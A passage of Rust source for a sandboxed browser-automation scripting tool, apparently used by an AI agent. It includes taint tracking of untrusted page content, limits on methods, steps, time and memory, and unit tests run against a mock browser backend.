        taint.locked().check_navigate(url)
    }

    fn record_outcome(&self, method: &str, nav_url: Option<&str>, outcome: &Value) {
        let Some(taint) = &self.taint else {
            return;
        };
        match method {
            "browser.navigate" => {
                if let Some(url) = nav_url {
                    taint.locked().record_clean_origin(url);
                }
            }
            "browser.state" => {
                if is_drive_tab_list_only(outcome) || outcome_is_local(outcome, &self.tabs()) {
                    return;
                }
                taint.locked().mark_untrusted(method);
            }
            "browser.find" | "browser.evaluate" | "browser.network" | "browser.console"
            | "browser.screenshot" => {
                if outcome_is_local(outcome, &self.tabs()) {
                    return;
                }
                taint.locked().mark_untrusted(method);
            }
            _ => {}
        }
    }
}

#[allow(clippy::too_many_arguments)]
pub(super) async fn run_tool(
    manager: &BrowserManager,
    agent_id: &str,
    project: &str,
    vault: Option<&ResolveVault>,
    resolve_profile: Option<&ResolveProfile>,
    profiles: &[AgentProfileInfo],
    params: &Value,
) -> Result<Value, String> {
    let script = params
        .get("script")
        .and_then(Value::as_str)
        .filter(|s| !s.trim().is_empty())
        .ok_or("script is required")?;
    let timeout_ms = params
        .get("timeoutMs")
        .and_then(Value::as_u64)
        .unwrap_or(DEFAULT_DRIVE_TIMEOUT_MS)
        .clamp(100, MAX_BLOCKING_MS);
    let taint = params
        .get("_taint")
        .and_then(DriveTaint::from_param)
        .map(Mutex::new);
    let backend = LiveBackend {
        manager,
        agent_id,
        project,
        vault,
        resolve_profile,
        profiles,
        upload_from: params
            .get("uploadFrom")
            .cloned()
            .unwrap_or_else(|| json!([project])),
        default_tab: requested_tab(params).map(str::to_owned),
        taint,
    };
    let mut out = run_drive(&backend, script, Duration::from_millis(timeout_ms)).await;
    if let (Some(taint_lock), Some(obj)) = (&backend.taint, out.as_object_mut()) {
        let t = taint_lock.locked();
        obj.insert(
            "_driveTaint".to_owned(),
            json!({
                "readUntrusted": t.saw_untrusted_in_drive,
                "cleanOrigins": t.new_clean_origins,
            }),
        );
    }
    Ok(out)
}

fn step_summary(method: &str, params: &Value) -> String {
    let str_of = |key: &str| params.get(key).and_then(Value::as_str);
    match method {
        "browser.navigate" => {
            if let Some(url) = str_of("url") {
                format!("open {url}")
            } else if let Some(go) = str_of("go") {
                format!("go {go}")
            } else {
                "navigate".into()
            }
        }
        "browser.click" => {
            let verb = if params.get("hover").and_then(Value::as_bool) == Some(true) {
                "hover"
            } else {
                "click"
            };
            if let Some(text) = str_of("text") {
                format!("{verb} \"{text}\"")
            } else if let Some(sel) = str_of("selector") {
                format!("{verb} {sel}")
            } else if let Some(idx) = params.get("index").and_then(Value::as_u64) {
                format!("{verb} [{idx}]")
            } else {
                verb.into()
            }
        }
        "browser.type" => {
            if let Some(field) = str_of("field") {
                format!("type into \"{field}\"")
            } else if let Some(sel) = str_of("selector") {
                format!("type into {sel}")
            } else {
                "type".into()
            }
        }
        "browser.select" => {
            let target = str_of("field")
                .or_else(|| str_of("selector"))
                .unwrap_or("select");
            format!("select in \"{target}\"")
        }
        "browser.upload" => {
            let count = params
                .get("paths")
                .and_then(Value::as_array)
                .map_or(0, Vec::len);
            format!("upload {count} file(s)")
        }
        "browser.dialog" => {
            let verb = if params.get("accept").and_then(Value::as_bool) == Some(true) {
                "accept"
            } else {
                "dismiss"
            };
            format!("{verb} dialog")
        }
        "browser.download" => format!("download {}", str_of("url").unwrap_or("asset")),
        "browser.screenshot" => match str_of("path") {
            Some(path) => format!("screenshot to {path}"),
            None => "screenshot".into(),
        },
        "browser.press" => format!("press {}", str_of("key").unwrap_or("key")),
        "browser.wait" => {
            if let Some(text) = str_of("text") {
                format!("wait for \"{text}\"")
            } else if let Some(sel) = str_of("selector") {
                format!("wait for {sel}")
            } else if let Some(url) = str_of("url") {
                format!("wait for url {url}")
            } else {
                "wait".into()
            }
        }
        _ => method.strip_prefix("browser.").unwrap_or(method).to_owned(),
    }
}

struct InvokeRequest {
    method: String,
    params: Value,
    reply: oneshot::Sender<Result<Value, String>>,
}

struct InFlight<'a> {
    step: usize,
    method: String,
    tab_id: Option<String>,
    nav_url: Option<String>,
    summary: String,
    reply: Option<oneshot::Sender<Result<Value, String>>>,
    future: Pin<Box<dyn Future<Output = Result<Value, String>> + 'a>>,
}

pub(crate) async fn run_drive(
    backend: &dyn DriveBackend,
    script: &str,
    timeout: Duration,
) -> Value {
    let runtime = match AsyncRuntime::new() {
        Ok(rt) => rt,
        Err(error) => {
            return json!({
                "ok": false,
                "error": format!("could not start browser_drive runtime: {error}"),
                "completedSteps": [],
            });
        }
    };
    runtime.set_memory_limit(DRIVE_MEMORY_LIMIT).await;
    runtime.set_max_stack_size(DRIVE_STACK_LIMIT).await;

    let deadline = Instant::now() + timeout;
    let timed_out = Arc::new(AtomicBool::new(false));
    {
        let timeout_flag = Arc::clone(&timed_out);
        runtime
            .set_interrupt_handler(Some(Box::new(move || {
                if Instant::now() >= deadline {
                    timeout_flag.store(true, Ordering::Release);
                    return true;
                }
                false
            })))
            .await;
    }

    let context = match AsyncContext::full(&runtime).await {
        Ok(ctx) => ctx,
        Err(error) => {
            return json!({
                "ok": false,
                "error": format!("could not initialize browser_drive context: {error}"),
                "completedSteps": [],
            });
        }
    };

    let (req_tx, mut req_rx) = mpsc::unbounded_channel::<InvokeRequest>();
    let tabs_snapshot = Arc::new(Mutex::new(backend.tabs()));
    let tabs_for_js = Arc::clone(&tabs_snapshot);
    let profiles_for_js =
        serde_json::to_string(&backend.profiles()).unwrap_or_else(|_| "[]".to_owned());
    let timers: Arc<Mutex<std::collections::HashMap<u64, oneshot::Sender<()>>>> =
        Arc::new(Mutex::new(std::collections::HashMap::new()));
    let timers_for_js = Arc::clone(&timers);
    let script_owned = script.to_owned();

    let js_fut = async move {
        let tx = req_tx;
        let result: Result<String, String> = context
            .async_with(async |ctx| {
                let globals = ctx.globals();

                let tx_invoke = tx.clone();
                let invoke_fn = Function::new(
                    ctx.clone(),
                    Async(move |method: String, params_json: String| {
                        let tx = tx_invoke.clone();
                        async move {
                            let answer = async {
                                let params: Value = serde_json::from_str(&params_json)
                                    .map_err(|e| format!("invalid parameters: {e}"))?;
                                let (reply_tx, reply_rx) = oneshot::channel();
                                tx.send(InvokeRequest {
                                    method,
                                    params,
                                    reply: reply_tx,
                                })
                                .map_err(|_| "browser_drive host stopped".to_owned())?;
                                reply_rx
                                    .await
                                    .map_err(|_| "browser_drive call aborted".to_owned())?
                            }
                            .await;
                            let envelope = match answer {
                                Ok(value) => json!({ "ok": value }),
                                Err(error) => json!({ "error": error }),
                            };
                            serde_json::to_string(&envelope)
                                .unwrap_or_else(|_| r#"{"error":"could not encode result"}"#.into())
                        }
                    }),
                )
                .map_err(|e| format!("could not register invoke: {e}"))?;
                globals
                    .set("__sikemuxInvoke", invoke_fn)
                    .map_err(|e| format!("could not set invoke: {e}"))?;

                let tabs_handle = Arc::clone(&tabs_for_js);
                let tabs_fn = Function::new(ctx.clone(), move || -> String {
                    let value = tabs_handle.locked().clone();
                    serde_json::to_string(&value).unwrap_or_else(|_| "[]".to_owned())
                })
                .map_err(|e| format!("could not register tabs: {e}"))?;
                globals
                    .set("__sikemuxTabs", tabs_fn)
                    .map_err(|e| format!("could not set tabs: {e}"))?;

                let profiles_json_str = profiles_for_js.clone();
                let profiles_fn = Function::new(ctx.clone(), move || -> String {
                    profiles_json_str.clone()
                })
                .map_err(|e| format!("could not register profiles: {e}"))?;
                globals
                    .set("__sikemuxProfiles", profiles_fn)
                    .map_err(|e| format!("could not set profiles: {e}"))?;

                let parse_url_fn = Function::new(
                    ctx.clone(),
                    move |input: String, base: Option<String>| -> String {
                        let envelope = match parse_url_for_js(&input, base.as_deref()) {
                            Ok(parts) => json!({ "ok": parts }),
                            Err(error) => json!({ "error": error }),
                        };
                        serde_json::to_string(&envelope)
                            .unwrap_or_else(|_| r#"{"error":"Invalid URL"}"#.into())
                    },
                )
                .map_err(|e| format!("could not register parseUrl: {e}"))?;
                globals
                    .set("__sikemuxParseUrl", parse_url_fn)
                    .map_err(|e| format!("could not set parseUrl: {e}"))?;

                let sleep_fn = Function::new(
                    ctx.clone(),
                    Async(move |ms: f64| async move {
                        let dur = Duration::from_millis((ms.clamp(0.0, 60_000.0)) as u64);
                        let left = deadline.saturating_duration_since(Instant::now());
                        tokio::time::sleep(dur.min(left)).await;
                    }),
                )
                .map_err(|e| format!("could not register sleep: {e}"))?;
                globals
                    .set("__sikemuxSleep", sleep_fn)
                    .map_err(|e| format!("could not set sleep: {e}"))?;

                let timers_wait = Arc::clone(&timers_for_js);
                let wait_timer_fn = Function::new(
                    ctx.clone(),
                    Async(move |id: f64, ms: f64| {
                        let timers = Arc::clone(&timers_wait);
                        async move {
                            let id = id as u64;
                            let dur = Duration::from_millis((ms.clamp(0.0, 60_000.0)) as u64);
                            let left = deadline.saturating_duration_since(Instant::now());
                            if left.is_zero() {
                                return false;
                            }
                            let (cancel_tx, cancel_rx) = oneshot::channel::<()>();
                            timers.locked().insert(id, cancel_tx);
                            let fire = tokio::select! {
                                biased;
                                _ = cancel_rx => false,
                                () = tokio::time::sleep(dur.min(left)) => {
                                    Instant::now() < deadline
                                }
                            };
                            timers.locked().remove(&id);
                            fire
                        }
                    }),
                )
                .map_err(|e| format!("could not register waitTimer: {e}"))?;
                globals
                    .set("__sikemuxWaitTimer", wait_timer_fn)
                    .map_err(|e| format!("could not set waitTimer: {e}"))?;

                let timers_cancel = Arc::clone(&timers_for_js);
                let cancel_timer_fn = Function::new(ctx.clone(), move |id: f64| {
                    if let Some(cancel) = timers_cancel.locked().remove(&(id as u64)) {
                        let _ = cancel.send(());
                    }
                })
                .map_err(|e| format!("could not register cancelTimer: {e}"))?;
                globals
                    .set("__sikemuxCancelTimer", cancel_timer_fn)
                    .map_err(|e| format!("could not set cancelTimer: {e}"))?;

                ctx.eval::<(), _>(DRIVE_SDK_JS)
                    .catch(&ctx)
                    .map_err(format_caught_error)?;

                let wrapped = format!(
                    "(async () => {{\n\
                     const __val = await (async () => {{\n{script_owned}\n}})();\n\
                     const __seen = new WeakSet();\n\
                     return JSON.stringify(__val === undefined ? null : __val, (_k, v) => {{\n\
                         if (typeof v === 'bigint' || typeof v === 'function' || typeof v === 'symbol') return String(v);\n\
                         if (typeof v === 'object' && v !== null) {{\n\
                             if (__seen.has(v)) return '[circular]';\n\
                             __seen.add(v);\n\
                         }}\n\
                         return v;\n\
                     }}) ?? 'null';\n\
                     }})()"
                );

                let promise: Promise<'_> = ctx
                    .eval(wrapped)
                    .catch(&ctx)
                    .map_err(format_caught_error)?;
                promise
                    .into_future::<String>()
                    .await
                    .catch(&ctx)
                    .map_err(format_caught_error)
            })
            .await;
        drop(tx);
        result
    };
    tokio::pin!(js_fut);

    let sleep_deadline = tokio::time::sleep_until(tokio::time::Instant::from_std(deadline));
    tokio::pin!(sleep_deadline);

    let mut in_flight: Vec<InFlight<'_>> = Vec::new();
    let mut completed_steps: Vec<Value> = Vec::new();
    let mut next_step: usize = 0;

    let js_outcome: Option<Result<String, String>> = std::future::poll_fn(|cx| {
        if sleep_deadline.as_mut().poll(cx).is_ready() {
            timed_out.store(true, Ordering::Release);
            for (_, cancel) in timers.locked().drain() {
                let _ = cancel.send(());
            }
            return Poll::Ready(None);
        }

        // First poll JS so it can enqueue new primitive calls or finish.
        if let Poll::Ready(result) = js_fut.as_mut().poll(cx) {
            return Poll::Ready(Some(result));
        }

        // Refresh tab snapshot and drain any newly queued primitive calls.
        while let Poll::Ready(Some(req)) = req_rx.poll_recv(cx) {
            if !ALLOWED_DRIVE_METHODS.contains(&req.method.as_str()) {
                let _ = req.reply.send(Err(format!(
                    "{} is not available inside browser_drive",
                    req.method
                )));
                continue;
            }
            if matches!(req.method.as_str(), "browser.navigate" | "browser.download") {
                if let Some(url) = req.params.get("url").and_then(Value::as_str) {
                    if let Err(error) = backend.check_navigate(url) {
                        let _ = req.reply.send(Err(error));
                        continue;
                    }
                }
            }
            if next_step >= MAX_DRIVE_STEPS {
                let _ = req.reply.send(Err(format!(
                    "browser_drive exceeded the {MAX_DRIVE_STEPS}-step limit"
                )));
                continue;
            }
            let step = next_step;
            next_step += 1;
            let summary = step_summary(&req.method, &req.params);
            let tab_id = requested_tab(&req.params).map(str::to_owned);
            let nav_url = (req.method == "browser.navigate")
                .then(|| {
                    req.params
                        .get("url")
                        .and_then(Value::as_str)
                        .map(str::to_owned)
                })
                .flatten();
            let future = backend.call(req.method.clone(), req.params);
            in_flight.push(InFlight {
                step,
                method: req.method,
                tab_id,
                nav_url,
                summary,
                reply: Some(req.reply),
                future,
            });
        }

        // Poll all in-flight backend calls concurrently (enables Promise.all across tabs).
        let mut idx = 0;
        let mut any_progressed = false;
        while idx < in_flight.len() {
            let ready = {
                let Some(entry) = in_flight.get_mut(idx) else {
                    break;
                };
                match entry.future.as_mut().poll(cx) {
                    Poll::Ready(res) => Some(res),
                    Poll::Pending => None,
                }
            };
            if let Some(res) = ready {
                let mut entry = in_flight.swap_remove(idx);
                any_progressed = true;
                *tabs_snapshot.locked() = backend.tabs();
                match res {
                    Ok(value) => {
                        backend.record_outcome(&entry.method, entry.nav_url.as_deref(), &value);
                        let resolved_tab = value
                            .get("tabId")
                            .and_then(Value::as_str)
                            .map(str::to_owned)
                            .or(entry.tab_id);
                        completed_steps.push(json!({
                            "step": entry.step,
                            "method": entry.method,
                            "tabId": resolved_tab,
                            "summary": entry.summary,
                        }));
                        if let Some(reply) = entry.reply.take() {
                            let _ = reply.send(Ok(value));
                        }
                    }
                    Err(error) => {
                        if let Some(reply) = entry.reply.take() {
                            let _ = reply.send(Err(error));
                        }
                    }
                }
            } else {
                idx += 1;
            }
        }

        if any_progressed {
            // Re-poll JS immediately so resolved promises continue without waiting another tick.
            if let Poll::Ready(result) = js_fut.as_mut().poll(cx) {
                return Poll::Ready(Some(result));
            }
            cx.waker().wake_by_ref();
        }
        Poll::Pending
    })
    .await;

    // Sort completedSteps by invocation order so parallel Promise.all steps read cleanly.
    completed_steps.sort_by_key(|entry| entry.get("step").and_then(Value::as_u64).unwrap_or(0));

    if timed_out.load(Ordering::Acquire) {
        return json!({
            "ok": false,
            "error": format!("browser_drive script timed out after {} ms", timeout.as_millis()),
            "completedSteps": completed_steps,
        });
    }

    match js_outcome {
        Some(Ok(raw)) => {
            if raw.len() > MAX_SCRIPT_RESULT {
                let cut = (0..=MAX_SCRIPT_RESULT)
                    .rev()
                    .find(|at| raw.is_char_boundary(*at))
                    .unwrap_or(0);
                return json!({
                    "ok": true,
                    "result": raw.get(..cut),
                    "truncated": true,
                    "completedSteps": completed_steps,
                });
            }
            let result = serde_json::from_str::<Value>(&raw).unwrap_or(Value::String(raw));
            json!({
                "ok": true,
                "result": result,
                "completedSteps": completed_steps,
            })
        }
        Some(Err(error)) => json!({
            "ok": false,
            "error": error,
            "completedSteps": completed_steps,
        }),
        None => json!({
            "ok": false,
            "error": format!("browser_drive script timed out after {} ms", timeout.as_millis()),
            "completedSteps": completed_steps,
        }),
    }
}

fn parse_url_for_js(input: &str, base: Option<&str>) -> Result<Value, String> {
    let parsed = match base {
        Some(base_str) => {
            let base_url =
                url::Url::parse(base_str).map_err(|_| format!("Invalid base URL: {base_str}"))?;
            base_url
                .join(input)
                .map_err(|_| format!("Invalid URL: {input}"))?
        }
        None => url::Url::parse(input).map_err(|_| format!("Invalid URL: {input}"))?,
    };
    let origin = parsed.origin().ascii_serialization();
    let protocol = format!("{}:", parsed.scheme());
    let host_str = parsed.host_str().unwrap_or_default().to_owned();
    let port = parsed.port().map(|p| p.to_string()).unwrap_or_default();
    let host = if port.is_empty() {
        host_str.clone()
    } else {
        format!("{host_str}:{port}")
    };
    let search = parsed
        .query()
        .filter(|q| !q.is_empty())
        .map(|q| format!("?{q}"))
        .unwrap_or_default();
    let hash = parsed
        .fragment()
        .filter(|f| !f.is_empty())
        .map(|f| format!("#{f}"))
        .unwrap_or_default();
    Ok(json!({
        "href": parsed.as_str(),
        "origin": origin,
        "protocol": protocol,
        "username": parsed.username(),
        "password": parsed.password().unwrap_or_default(),
        "host": host,
        "hostname": host_str,
        "port": port,
        "pathname": parsed.path(),
        "search": search,
        "hash": hash,
    }))
}

fn format_caught_error(error: CaughtError<'_>) -> String {
    match error {
        CaughtError::Exception(exc) => {
            let msg = exc.message().unwrap_or_default();
            if msg.is_empty() {
                format!("{exc:?}")
            } else {
                msg
            }
        }
        CaughtError::Value(val) => format!("{val:?}"),
        CaughtError::Error(err) => err.to_string(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::atomic::AtomicUsize;

    struct MockBackend {
        tabs: Mutex<Vec<Value>>,
        in_flight_now: AtomicUsize,
        max_concurrent: AtomicUsize,
        call_delay: Duration,
        last_eval_timeout: Mutex<Option<u64>>,
    }

    impl MockBackend {
        fn new() -> Self {
            Self {
                tabs: Mutex::new(vec![
                    json!({ "id": "tab-1", "title": "One", "url": "https://one.test", "active": true, "yours": false }),
                    json!({ "id": "tab-2", "title": "Two", "url": "https://two.test", "active": false, "yours": false }),
                ]),
                in_flight_now: AtomicUsize::new(0),
                max_concurrent: AtomicUsize::new(0),
                call_delay: Duration::from_millis(40),
                last_eval_timeout: Mutex::new(None),
            }
        }
    }

    impl DriveBackend for MockBackend {
        fn call<'a>(
            &'a self,
            method: String,
            params: Value,
        ) -> Pin<Box<dyn Future<Output = Result<Value, String>> + 'a>> {
            Box::pin(async move {
                let current = self.in_flight_now.fetch_add(1, Ordering::AcqRel) + 1;
                self.max_concurrent.fetch_max(current, Ordering::AcqRel);
                if !self.call_delay.is_zero() {
                    tokio::time::sleep(self.call_delay).await;
                }
                self.in_flight_now.fetch_sub(1, Ordering::AcqRel);

                match method.as_str() {
                    "browser.navigate" => {
                        let url = params
                            .get("url")
                            .and_then(Value::as_str)
                            .unwrap_or("https://new.test");
                        let tab_id = if params.get("newTab").and_then(Value::as_bool) == Some(true)
                        {
                            let mut tabs = self.tabs.locked();
                            let id = format!("tab-{}", tabs.len() + 1);
                            tabs.push(json!({ "id": id, "title": url, "url": url, "active": false, "yours": false }));
                            id
                        } else {
                            params
                                .get("tabId")
                                .and_then(Value::as_str)
                                .unwrap_or("tab-1")
                                .to_owned()
                        };
                        Ok(json!({ "tabId": tab_id, "url": url, "title": url, "loading": false }))
                    }
                    "browser.state" => {
                        let tab_id = params
                            .get("tabId")
                            .and_then(Value::as_str)
                            .unwrap_or("tab-1");
                        Ok(
                            json!({ "tabId": tab_id, "text": format!("body of {tab_id}"), "elements": "" }),
                        )
                    }
                    "browser.click" => {
                        if params.get("text").and_then(Value::as_str) == Some("Missing") {
                            return Err("nothing shows or is labelled \"Missing\"".into());
                        }
                        let tab_id = params
                            .get("tabId")
                            .and_then(Value::as_str)
                            .unwrap_or("tab-1");
                        Ok(json!({ "tabId": tab_id, "action": "clicked" }))
                    }
                    "browser.type" => {
                        let tab_id = params
                            .get("tabId")
                            .and_then(Value::as_str)
                            .unwrap_or("tab-1");
                        Ok(json!({
                            "tabId": tab_id,
                            "typed": 5,
                            "selector": params.get("selector").cloned().unwrap_or(Value::Null),
                            "field": params.get("field").cloned().unwrap_or(Value::Null),
                            "text": params.get("text").cloned().unwrap_or(Value::Null),
                            "replace": params.get("replace").cloned().unwrap_or(Value::Null),
                        }))
                    }
                    "browser.select" => Ok(json!({
                        "tabId": params.get("tabId").and_then(Value::as_str).unwrap_or("tab-1"),
                        "selected": params.get("value").cloned().unwrap_or(Value::Null),
                        "field": params.get("field").cloned().unwrap_or(Value::Null),
                    })),
                    "browser.upload" => Ok(json!({
                        "tabId": params.get("tabId").and_then(Value::as_str).unwrap_or("tab-1"),
                        "uploaded": params.get("paths").cloned().unwrap_or_else(|| json!([])),
                        "selector": params.get("selector").cloned().unwrap_or(Value::Null),
                    })),
                    "browser.dialog" => Ok(json!({
                        "tabId": params.get("tabId").and_then(Value::as_str).unwrap_or("tab-1"),
                        "accepted": params.get("accept").cloned().unwrap_or(Value::Null),
                        "text": params.get("text").cloned().unwrap_or(Value::Null),
                    })),
                    "browser.download" => Ok(json!({
                        "tabId": params.get("tabId").and_then(Value::as_str).unwrap_or("tab-1"),
                        "path": "/tmp/desk-downloads/photo.jpg",
                        "mimeType": "image/jpeg",
                        "bytes": 4200,
                        "url": params.get("url").cloned().unwrap_or(Value::Null),
                        "filename": params.get("filename").cloned().unwrap_or(Value::Null),
                    })),
                    "browser.screenshot" => Ok(json!({
                        "tabId": params.get("tabId").and_then(Value::as_str).unwrap_or("tab-1"),
                        "path": params.get("path").cloned().unwrap_or(Value::Null),
                        "selector": params.get("selector").cloned().unwrap_or(Value::Null),
                        "mimeType": "image/png",
                        "width": 2400,
                        "height": 1350,
                        "bytes": 123456,
                    })),
                    "browser.evaluate" => {
                        *self.last_eval_timeout.locked() =
                            params.get("timeoutMs").and_then(Value::as_u64);
                        Ok(json!({
                            "tabId": params.get("tabId").and_then(Value::as_str).unwrap_or("tab-1"),
                            "result": params.get("script").cloned().unwrap_or(Value::Null),
                            "timeoutMs": params.get("timeoutMs").cloned().unwrap_or(Value::Null),
                        }))
                    }
                    _ => Ok(json!({ "ok": true })),
                }
            })
        }

        fn tabs(&self) -> Value {
            Value::Array(self.tabs.locked().clone())
        }
    }

    #[tokio::test]
    async fn browser_drive_runs_promise_all_across_multiple_tabs_in_parallel() {
        let backend = MockBackend::new();
        let script = r#"
            const [t1, t2, t3] = await Promise.all([
                browser.open("https://a.test", { background: true }),
                browser.open("https://b.test", { background: true }),
                browser.open("https://c.test", { background: true }),
            ]);
            const states = await Promise.all([t1.state(), t2.state(), t3.state()]);
            return states.map(s => ({ id: s.tabId, text: s.text }));
        "#;
        let out = run_drive(&backend, script, Duration::from_secs(5)).await;
        assert_eq!(out["ok"], json!(true), "unexpected output: {out}");
        assert!(
            backend.max_concurrent.load(Ordering::Acquire) >= 2,
            "expected concurrent execution across tabs, max_concurrent was {}",
            backend.max_concurrent.load(Ordering::Acquire)
        );
        let arr = out["result"].as_array().expect("result array");
        assert_eq!(arr.len(), 3);
        assert_eq!(out["completedSteps"].as_array().map(Vec::len), Some(6));
    }

    #[tokio::test]
    async fn browser_drive_sandbox_has_no_host_globals() {
        let backend = MockBackend::new();
        let script = r#"
            return {
                hasRequire: typeof require !== "undefined",
                hasProcess: typeof process !== "undefined",
                hasFetch: typeof fetch !== "undefined",
                hasWindow: typeof window !== "undefined",
                hasDocument: typeof document !== "undefined",
                hasBrowser: typeof browser === "object" && typeof browser.open === "function",
                tabsCount: browser.tabs().length,
            };
        "#;
        let out = run_drive(&backend, script, Duration::from_secs(5)).await;
        assert_eq!(out["ok"], json!(true), "unexpected output: {out}");
        assert_eq!(
            out["result"],
            json!({
                "hasRequire": false,
                "hasProcess": false,
                "hasFetch": false,
                "hasWindow": false,
                "hasDocument": false,
                "hasBrowser": true,
                "tabsCount": 2,
            })
        );
    }

    #[tokio::test]
    async fn browser_drive_enforces_timeout_on_infinite_loop() {
        let backend = MockBackend::new();
        let started = Instant::now();
        let out = run_drive(&backend, "while (true) {}", Duration::from_millis(120)).await;
        assert_eq!(out["ok"], json!(false));
        let err = out["error"].as_str().unwrap_or_default();
        assert!(
            err.contains("timed out"),
            "expected timeout error, got: {err}"
        );
        assert!(
            started.elapsed() < Duration::from_secs(2),
            "timeout took too long: {:?}",
            started.elapsed()
        );
    }

    #[tokio::test]
    async fn browser_drive_optional_swallows_normal_errors() {
        let mut backend = MockBackend::new();
        backend.call_delay = Duration::ZERO;
        let script = r#"
            const tab = browser.tab("tab-1");
            const skipped = await tab.click("Missing", { optional: true });
            const st = await tab.state();
            return { skipped, text: st.text };
        "#;
        let out = run_drive(&backend, script, Duration::from_secs(5)).await;
        assert_eq!(out["ok"], json!(true), "unexpected output: {out}");
        assert_eq!(out["result"]["skipped"]["skipped"], json!(true));
        assert_eq!(out["result"]["text"], json!("body of tab-1"));
    }

    #[tokio::test]
    async fn browser_drive_enforces_memory_limit() {
        let backend = MockBackend::new();
        let script = r#"
            const chunks = [];
            for (let i = 0; i < 200; i++) {
                chunks.push("x".repeat(1024 * 1024));
            }
            return chunks.length;
        "#;
        let out = run_drive(&backend, script, Duration::from_secs(5)).await;
        assert_eq!(out["ok"], json!(false), "expected OOM failure: {out}");
        assert!(
            out["error"].as_str().is_some_and(|e| !e.is_empty()),
            "expected non-empty error: {out}"
        );
    }

    #[tokio::test]
    async fn browser_drive_tab_exposes_select_upload_dialog_and_download() {
        let mut backend = MockBackend::new();
        backend.call_delay = Duration::ZERO;
        let script = r##"
            const tab = browser.tab("tab-1");
            const sel = await tab.select("#state", "Karnataka");
            const up = await tab.upload('input[type="file"]', ["/tmp/pan.pdf"]);
            const dlg = await tab.dialog("accept", "confirmed");
            const dl = await tab.download("https://lh3.googleusercontent.com/abc", { filename: "photo.jpg" });
            return { sel, up, dlg, dl };
        "##;
        let out = run_drive(&backend, script, Duration::from_secs(5)).await;
        assert_eq!(out["ok"], json!(true), "unexpected output: {out}");
        assert_eq!(out["result"]["sel"]["selected"], json!("Karnataka"));
        assert_eq!(out["result"]["sel"]["field"], json!("#state"));
        assert_eq!(out["result"]["up"]["uploaded"], json!(["/tmp/pan.pdf"]));
        assert_eq!(
            out["result"]["up"]["selector"],
            json!("input[type=\"file\"]")
        );
        assert_eq!(out["result"]["dlg"]["accepted"], json!(true));
        assert_eq!(out["result"]["dlg"]["text"], json!("confirmed"));
        assert_eq!(
            out["result"]["dl"]["path"],
            json!("/tmp/desk-downloads/photo.jpg")
        );
        assert_eq!(out["result"]["dl"]["mimeType"], json!("image/jpeg"));
        assert_eq!(out["result"]["dl"]["bytes"], json!(4200));
        assert_eq!(out["result"]["dl"]["filename"], json!("photo.jpg"));
    }

    #[tokio::test]
    async fn browser_drive_screenshot_forwards_path_shorthand_and_options() {
        let mut backend = MockBackend::new();
        backend.call_delay = Duration::ZERO;
        let script = r##"
            const tab = browser.tab("tab-1");
            const obj = await tab.screenshot({ path: "shots/card.png", selector: "#card" });
            const str = await tab.screenshot("shots/full.png");
            return { obj, str };
        "##;
        let out = run_drive(&backend, script, Duration::from_secs(5)).await;
        assert_eq!(out["ok"], json!(true), "unexpected output: {out}");
        assert_eq!(out["result"]["obj"]["path"], json!("shots/card.png"));
        assert_eq!(out["result"]["obj"]["selector"], json!("#card"));
        assert_eq!(out["result"]["obj"]["width"], json!(2400));
        assert_eq!(out["result"]["obj"]["height"], json!(1350));
        assert_eq!(out["result"]["obj"]["bytes"], json!(123456));
        assert_eq!(out["result"]["str"]["path"], json!("shots/full.png"));
    }

    #[tokio::test]
    async fn browser_drive_type_merges_target_object_with_text_and_opts() {
        let mut backend = MockBackend::new();
        backend.call_delay = Duration::ZERO;
        let script = r##"
            const tab = browser.tab("tab-1");
            const a = await tab.type({ selector: "#q" }, "hello");
            const b = await tab.type({ selector: "#q" }, "world", { replace: true });
            const c = await tab.type({ selector: "#q", text: "inline" });
            return { a, b, c };
        "##;
        let out = run_drive(&backend, script, Duration::from_secs(5)).await;
        assert_eq!(out["ok"], json!(true), "unexpected output: {out}");
        assert_eq!(out["result"]["a"]["selector"], json!("#q"));
        assert_eq!(out["result"]["a"]["text"], json!("hello"));
        assert_eq!(out["result"]["b"]["selector"], json!("#q"));
        assert_eq!(out["result"]["b"]["text"], json!("world"));
        assert_eq!(out["result"]["b"]["replace"], json!(true));
        assert_eq!(out["result"]["c"]["selector"], json!("#q"));
        assert_eq!(out["result"]["c"]["text"], json!("inline"));
    }

    #[tokio::test]
    async fn browser_drive_fill_passes_vault_ref_with_replace_true() {
        let mut backend = MockBackend::new();
        backend.call_delay = Duration::ZERO;
        let script = r##"
            const tab = browser.tab("tab-1");
            const filled = await tab.fill("Card number", "vault:vlt_card.card_number");
            const uploaded = await tab.upload('input[type="file"]', "vault:vlt_doc");
            return { filled, uploaded };
        "##;
        let out = run_drive(&backend, script, Duration::from_secs(5)).await;
        assert_eq!(out["ok"], json!(true), "unexpected output: {out}");
        assert_eq!(
            out["result"]["filled"]["text"],
            json!("vault:vlt_card.card_number")
        );
        assert_eq!(out["result"]["filled"]["replace"], json!(true));
        assert_eq!(
            out["result"]["uploaded"]["uploaded"],
            json!(["vault:vlt_doc"])
        );
    }

    #[tokio::test]
    async fn browser_drive_provides_url_and_url_search_params() {
        let mut backend = MockBackend::new();
        backend.call_delay = Duration::ZERO;
        let script = r#"
            const u = new URL("/flights?from=SFO&to=JFK#top", "http://t1.localhost:8000/home");
            u.searchParams.set("to", "BOS");
            u.searchParams.append("cabin", "economy plus");
            const rel = new URL("../deals", u.href);
            const params = new URLSearchParams({ a: "1", b: "two words" });
            params.sort();
            return {
                href: u.href,
                origin: u.origin,
                hostname: u.hostname,
                port: u.port,
                pathname: u.pathname,
                search: u.search,
                hash: u.hash,
                from: u.searchParams.get("from"),
                to: u.searchParams.get("to"),
                cabin: u.searchParams.get("cabin"),
                relHref: rel.href,
                paramsStr: params.toString(),
                canParseGood: URL.canParse("https://example.test/x"),
                canParseBad: URL.canParse("not a url"),
                parsedNull: URL.parse(":::"),
            };
        "#;
        let out = run_drive(&backend, script, Duration::from_secs(5)).await;
        assert_eq!(out["ok"], json!(true), "unexpected output: {out}");
        assert_eq!(
            out["result"]["href"],
            json!("http://t1.localhost:8000/flights?from=SFO&to=BOS&cabin=economy+plus#top")
        );
        assert_eq!(out["result"]["origin"], json!("http://t1.localhost:8000"));
        assert_eq!(out["result"]["hostname"], json!("t1.localhost"));
        assert_eq!(out["result"]["port"], json!("8000"));
        assert_eq!(out["result"]["from"], json!("SFO"));
        assert_eq!(out["result"]["to"], json!("BOS"));
        assert_eq!(out["result"]["cabin"], json!("economy plus"));
        assert_eq!(
            out["result"]["relHref"],
            json!("http://t1.localhost:8000/deals")
        );
